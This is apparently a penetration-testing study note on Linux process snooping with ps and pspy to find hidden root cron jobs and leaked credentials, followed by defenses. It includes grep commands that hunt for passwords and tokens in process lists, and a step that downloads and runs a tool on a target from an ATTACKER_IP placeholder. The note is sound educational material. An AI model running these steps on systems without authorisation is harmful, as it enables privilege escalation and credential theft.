---
title: "Process Snooping"
created: 2026-11-01
updated: 2026-12-25
type: technique
tags: [technique, privesc, linux, enumeration]
---

Observing running processes to discover hidden cron jobs, background scripts, and secrets passed as command-line arguments. On a default system any user can see every process's full command line, even root's, because `/proc/<pid>/cmdline` is world-readable.

---

## Why It Matters

Other users can't read root's personal crontab or the scripts in `/root/`, so a search through configuration files doesn't reveal them. The processes they start are visible to every user, but often for less than a second. Finding such a job requires monitoring the process list while it runs.

---

## Polling Approach

Running `ps` repeatedly works on every system without uploading a tool:

```bash
ps aux
ps aux | grep -i pass
ps aux | grep -i key
ps aux | grep -i token
watch -n 1 'ps aux'
```

This shows services and long-running jobs. A script that finishes in 40 milliseconds almost always falls between two calls.

---

## Event-Driven Approach: pspy

pspy uses file system events to detect new processes. Almost every program opens a library under `/usr` when it starts, and the kernel reports such accesses through **inotify**. pspy watches `/usr`, `/tmp`, `/etc`, `/home`, `/var`, and `/opt` by default. Each event triggers a scan of `/proc`, usually while the new process is still running.

![A root job of 40 milliseconds falls between two ps calls one second apart. pspy is triggered by the library access and reads /proc in time](../../Attachments/figures/process-snooping-timeline.svg)

pspy doesn't need root and doesn't bypass any permission, because it reads only files in `/proc` that every user can read. A very short process can still end between the event and the scan. Run pspy for several minutes, and longer than the interval of the job you expect.

```bash
./pspy64
```

| Flag | Purpose |
|------|---------|
| `-p` | Print commands (on by default) |
| `-f` | Print file system events as well |
| `-i 1000` | Also scan `/proc` every 1000 ms |
| `-r DIR` | Watch this directory and everything below it |

Each line shows the time, UID, PID, and full command line:

```
2026/11/16 01:06:11 CMD: UID=0  PID=1682 | /bin/bash /root/run-backup.sh
2026/11/16 01:06:11 CMD: UID=0  PID=1684 | tar -czf /var/backup/syslog.tar.gz /var/log/syslog
```

### What to Look For

1. **Recurring root processes.** Lines with `UID=0` that repeat at a fixed interval belong to a scheduled job.
2. **Writable files in the chain.** Check every path in the command lines, including scripts and programs started by the first script, with `ls -l` on the file and `ls -ld` on its directory. Write access to one of them is enough.
3. **Credentials in arguments.** Passwords and tokens for databases and backup tools appear in clear text.

### Getting pspy on Target

```bash
# On attacker: serve the binary
python3 -m http.server 8000

# On target: download and run
wget http://ATTACKER_IP:8000/pspy64
chmod +x pspy64
./pspy64
```

`pspy32` and `pspy64` are static builds of about 4 MB that run almost anywhere. `pspy32s` and `pspy64s` are about 1 MB, but need libc on the target.

---

## Defense

- Never pass secrets as command-line arguments. They're visible to all users via `/proc`
- Use environment variables, config files with `chmod 600`, or a secrets manager instead. `/proc/<pid>/environ` is readable only by the process owner and root
- Mount `/proc` with `hidepid=2` to hide other users' processes, for example `mount -o remount,hidepid=2 /proc`. pspy then only sees your own. Test it first, since some monitoring and session services expect to read `/proc`

---

## Related Notes

- [[Linux Processes]] — what `/proc` shows, and to whom
- [[Automated Enumeration Tools]] — LinPEAS, LinEnum, and other scanners
- [[Exploiting Crontab]] — exploiting cron jobs once found
- [[Methodology]] — where process snooping fits in enumeration

## References

- [pspy project page](https://github.com/DominicBreuker/pspy)
